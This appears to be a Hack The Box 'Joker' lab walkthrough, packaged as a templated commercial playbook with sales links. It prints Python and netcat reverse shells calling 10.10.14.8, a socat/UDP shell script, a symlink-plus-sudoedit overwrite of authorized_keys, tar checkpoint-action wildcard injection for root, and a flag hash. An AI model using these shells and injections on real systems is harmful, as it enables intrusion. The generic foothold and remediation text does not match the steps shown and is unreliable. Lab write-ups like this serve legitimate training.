# ⚡ SecLabs Playbook: Joker

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Hard-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Joker** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Joker` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Hard |
| **CVE(s)** | N/A |
| **Initial Entry** | Tomcat/Struts OGNL RCE / Manager WAR |
| **Escalation Path** | Escalada vía backups/cron de backups mal configurado (lectura/escritura de ficheros de copia de seguridad) → root |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Tomcat/Struts OGNL RCE / Manager WAR |
| **04** | **Privilege Escalation** | Escalada vía backups/cron de backups mal configurado (lectura/escritura de ficheros de copia de seguridad) → root |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

![step_01.png](./images/step_01.png)

![step_02.png](./images/step_02.png)

![step_03.png](./images/step_03.png)

![step_04.png](./images/step_04.png)

![step_05.png](./images/step_05.png)

![step_06.png](./images/step_06.png)

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

```jsx
import pty, os, socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("10.10.14.8", 9001))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
pty.spawn("/bin/bash")
```

![step_11.png](./images/step_11.png)

![step_12.png](./images/step_12.png)

O 

```jsx
import os
os.system("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 10.10.14.8 9001 -u >/tmp/f &")
```

![step_13.png](./images/step_13.png)

```jsx
ln -s /home/alekos/.ssh/authorized_keys layout.html
```

´

![step_14.png](./images/step_14.png)

```jsx
**sudoedit -u alekos /var/www/testing/test/layout.html**
```

![step_15.png](./images/step_15.png)

![step_16.png](./images/step_16.png)

9c7c9df2d192f52dacd0c874c8094a6b

![step_17.png](./images/step_17.png)

Escalada 

![step_18.png](./images/step_18.png)

![step_19.png](./images/step_19.png)

![step_20.png](./images/step_20.png)

![step_21.png](./images/step_21.png)

![step_22.png](./images/step_22.png)

```jsx
alekos@joker:~/development$ cat > udp.sh << 'SH'
> #!/bin/sh
> LHOST="10.10.14.8"
> LPORT="9002"
> 
> if command -v socat >/dev/null 2>&1; then
>   exec socat exec:'/bin/bash -li',pty,stderr,setsid,sigint,sane udp:${LHOST}:${LPORT}
> else
>   # Fallback sin socat: puede ser poco interactivo
>   /bin/bash -c "bash -i >& /dev/udp/${LHOST}/${LPORT} 0>&1"
> fi
> SH
alekos@joker:~/development$ chmod +x udp.sh
alekos@joker:~/development$ rm -f -- --checkpoint=1 -- '--checkpoint-action=exec=sh udp.sh'
alekos@joker:~/development$ touch -- --checkpoint=1
alekos@joker:~/development$ touch -- '--checkpoint-action=exec=sh udp.sh'
alekos@joker:~/development$ 
alekos@joker:~/development$ 

```

cat /root/root.txt

![step_23.png](./images/step_23.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Tomcat/Struts OGNL RCE / Manager WAR** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Escalada vía backups/cron de backups mal configurado (lectura/escritura de ficheros de copia de seguridad) → root** | Enforce root ownership and `750` / `700` permissions on all administrative cron jobs and automation scripts. | `find /etc/cron* /var/spool/cron /opt -type f -perm -002 -ls` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Tomcat/Struts OGNL RCE / Manager WAR) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Escalada vía backups/cron de backups mal configurado (lectura/escritura de ficheros de copia de seguridad) → root) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
